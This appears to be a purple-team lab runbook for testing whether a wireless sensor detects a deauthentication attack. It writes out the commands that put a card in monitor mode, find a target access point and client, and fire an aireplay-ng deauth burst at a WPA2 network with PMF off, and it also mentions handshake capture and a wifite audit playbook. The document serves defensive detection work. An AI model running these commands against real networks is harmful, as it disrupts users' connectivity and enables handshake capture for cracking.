# First purple-loop run — Cell 1 (WPA2 / 2.4 GHz / deauth lands)

**Goal:** Ragnar OS-Ulfbehrt sends a small, scoped deauth at the Windows dummy on the WPA2 network (2.4 GHz, PMF
off). Ragnar OS/Heimdallr should trace it — sender, target, reason, RSSI, channel — and the dummy should
drop and rejoin. This is the first end-to-end calibration: Ragnar OS-Ulfbehrt generates, Ragnar OS sees it.

**Authorization:** lab gear only, on your isolated lab network. Keep the deauth count small (this is a
countable test, not a flood) and watch for spill onto the office/neighbour networks.

---

## Your networks (from the controller)

| SSID | AP | PMF | Band now | Role |
|---|---|---|---|---|
| **Example_NoPMF** | AP1_NoPMF | off | 2.4 GHz | Cell 1 target — deauth lands |
| **Example_WPA3** | AP2_WPA3 | required | 2.4 GHz | Cell 2 target — no-op |

Both are on 2.4 GHz now, so **cells 1 and 2 are runnable immediately** — no 5 GHz move or dual-band
device needed. Move a network to 5 GHz for cells 3–4.

## Values to fill in

| Token | Meaning | Where to get it |
|---|---|---|
| `<ATK_IF>` | Ragnar OS-Ulfbehrt's attack radio | **`wlan0`** — onboard, free (Ragnar OS-Ulfbehrt's uplink is ethernet) |
| `<MON_IF>` | the monitor interface it becomes | `airmon-ng start wlan0` → usually **`wlan0mon`** |
| `<NOPMF_BSSID>` | **AP1_NoPMF**'s BSSID on 2.4 GHz | the discovery scan (Step 2), or AP1_NoPMF's detail in the controller |
| `<NOPMF_CH>` | **AP1_NoPMF**'s 2.4 GHz channel (1/6/11) | same |
| `<WIN_MAC>` | Windows dummy's associated Wi-Fi MAC | the dummy's adapter, or the airodump step below |

---

## Pre-flight

- [ ] **PMF OFF** on **Example_NoPMF** (the name says it's done — confirm at the controller).
- [ ] **Example_NoPMF is on 2.4 GHz** and the **Windows dummy is associated** to it and idle.
- [ ] **Ragnar OS-Ulfbehrt's attack radio is free.** ✓ Ragnar OS-Ulfbehrt's uplink is **ethernet**, so onboard `wlan0` is free for
      monitor+injection and the attack can't drop Ragnar OS-Ulfbehrt's own connection.
- [ ] Ragnar OS-Ulfbehrt's **uplink is wired** (or on a non-target SSID) — so the attack radio is free *and* you don't
      deauth your own control plane. If the uplink is wireless on this radio, **do not** run
      `airmon-ng check kill` below.
- [ ] **Ragnar OS: focus the sensor on `<NOPMF_CH>`.** Wi-Fi Defense → tick *"Listen only on your networks'
      channels"* (or set channel focus) so the sensor is parked on the target channel. This is the #1
      silent failure if skipped.
- [ ] Note Ragnar OS's **current deauth count** (baseline) so the jump is obvious.

---

## Ragnar OS-Ulfbehrt — bring up monitor mode and fire a scoped deauth

> **Ragnar OS-Ulfbehrt's uplink is ethernet, so `wlan0` is free to inject** — no conflict, and remote control stays on
> the wire through the attack. (Ragnar OS's uplink is wired too, so Ragnar OS keeps reporting live while Ragnar OS-Ulfbehrt
> fires.) `airmon-ng check kill` below is safe — it won't touch the wired uplink.

1. Monitor mode on the attack radio. The onboard **Broadcom 43455 (Nexmon)** does monitor mode on
   `wlan0` **in place** — `airmon-ng start` tries to add a separate `wlan0mon` VIF and throws
   `Operation not supported (-95)` on this chip. So switch `wlan0` directly, and use **`wlan0`** as
   `<MON_IF>` everywhere below:
   ```bash
   sudo airmon-ng check kill          # safe here — Ragnar OS-Ulfbehrt's uplink is ethernet, not Wi-Fi
   sudo ip link set wlan0 down
   sudo iw dev wlan0 set type monitor
   sudo ip link set wlan0 up
   iw dev wlan0 info                  # confirm it says: type monitor
   ```
   *(If `-95` persists here too, the driver is wedged from a prior run — `sudo reboot` Ragnar OS-Ulfbehrt, then redo.)*
2. **Discover AP1_NoPMF, then confirm the Windows client.** Scan 2.4 GHz and read off `Example_NoPMF`'s
   BSSID and channel:
   ```bash
   sudo airodump-ng --band bg <MON_IF>
   ```
   Note AP1_NoPMF's BSSID (`<NOPMF_BSSID>`) and channel (`<NOPMF_CH>`) on the `Example_NoPMF` row, then
   confirm the Windows station is associated:
   ```bash
   sudo airodump-ng -c <NOPMF_CH> --bssid <NOPMF_BSSID> <MON_IF>
   ```
   `<WIN_MAC>` should appear as a station under the AP. Ctrl-C when confirmed. *(Example_WPA3 / AP2_WPA3
   shows too — it's also on 2.4 now — so make sure you target the NoPMF BSSID, not it.)*
3. Fire a **small, scoped** deauth burst at that one client (count 5 — a clean, countable event, not a
   flood):
   ```bash
   sudo aireplay-ng --deauth 5 -a <NOPMF_BSSID> -c <WIN_MAC> <MON_IF>
   ```

*(Engine alternative, once the loop is proven: the **Wireless WPA/WPS Audit** playbook in the ⚔
Engagements tab, with iface `<MON_IF>`, BSSID `<NOPMF_BSSID>`, channel `<NOPMF_CH>`. It runs a broader
wifite flow; the manual burst above is cleaner for a first single-variable check.)*

---

## Ragnar OS — confirm the trace (the pass)

- [ ] Deauth count **jumps above baseline**.
- [ ] Heimdallr Nodes / Timeline shows the event with:
      - target = `<WIN_MAC>`
      - BSSID = `<NOPMF_BSSID>`, channel = `<NOPMF_CH>`
      - a **reason code**, an **RSSI**, and **PMF = off / none**
- [ ] The Windows dummy **drops and rejoins** → the Timeline shows the rejoin (and, if deep scan /
      handshake capture is on, a handshake is caught on reconnect).
- [ ] **Ground-truth match:** the traced target == `<WIN_MAC>` and channel == `<NOPMF_CH>`. That match
      is the win.

**PASS:** counter jumps, correct target/BSSID/channel traced, client rejoined (+ handshake if scanning).

**If nothing traced:** check Ragnar OS's channel focus is on `<NOPMF_CH>`; confirm the client was associated;
confirm the deauth actually fired (airodump showed the client). **If the client didn't drop:** re-check
PMF is off at the controller (the old 2.4 dongle should be unprotected regardless).

---

## Cleanup

```bash
sudo ip link set wlan0 down
sudo iw dev wlan0 set type managed
sudo ip link set wlan0 up
sudo systemctl restart NetworkManager
```
Log the counts, MACs, RSSI, reason code, and whether the handshake was caught.

---

## Extend to the rest of the matrix

Same procedure, these swaps (run **3 before 4** so 5 GHz injection is proven before you trust the PMF
no-op):

| Cell | Net | Band | PMF | Victim | Expect |
|---|---|---|---|---|---|
| 1 | WPA2 | 2.4 | off | Windows (old dongle) | **Lands** — this runbook |
| 2 | WPA3 | 2.4 | required | Mint | **No-op**; Heimdallr reports PMF; client stays up |
| 3 | WPA2 | 5 | off | Mint (or the new dual-band device) | **Lands**; **pin AP to 20 MHz**; proves 5 GHz injection |
| 4 | WPA3 | 5 | required | Mint | **No-op**; trust it only after cell 3 fired |

Per cell: re-point Ragnar OS's channel focus to that AP's channel; on 5 GHz pin the AP to 20 MHz (the XIAO
decodes only 20 MHz); make sure the victim is associated before firing. For the no-op cells (2, 4),
"the deauth did nothing" **is** the pass — confirm Heimdallr reports PMF and the client stayed connected.
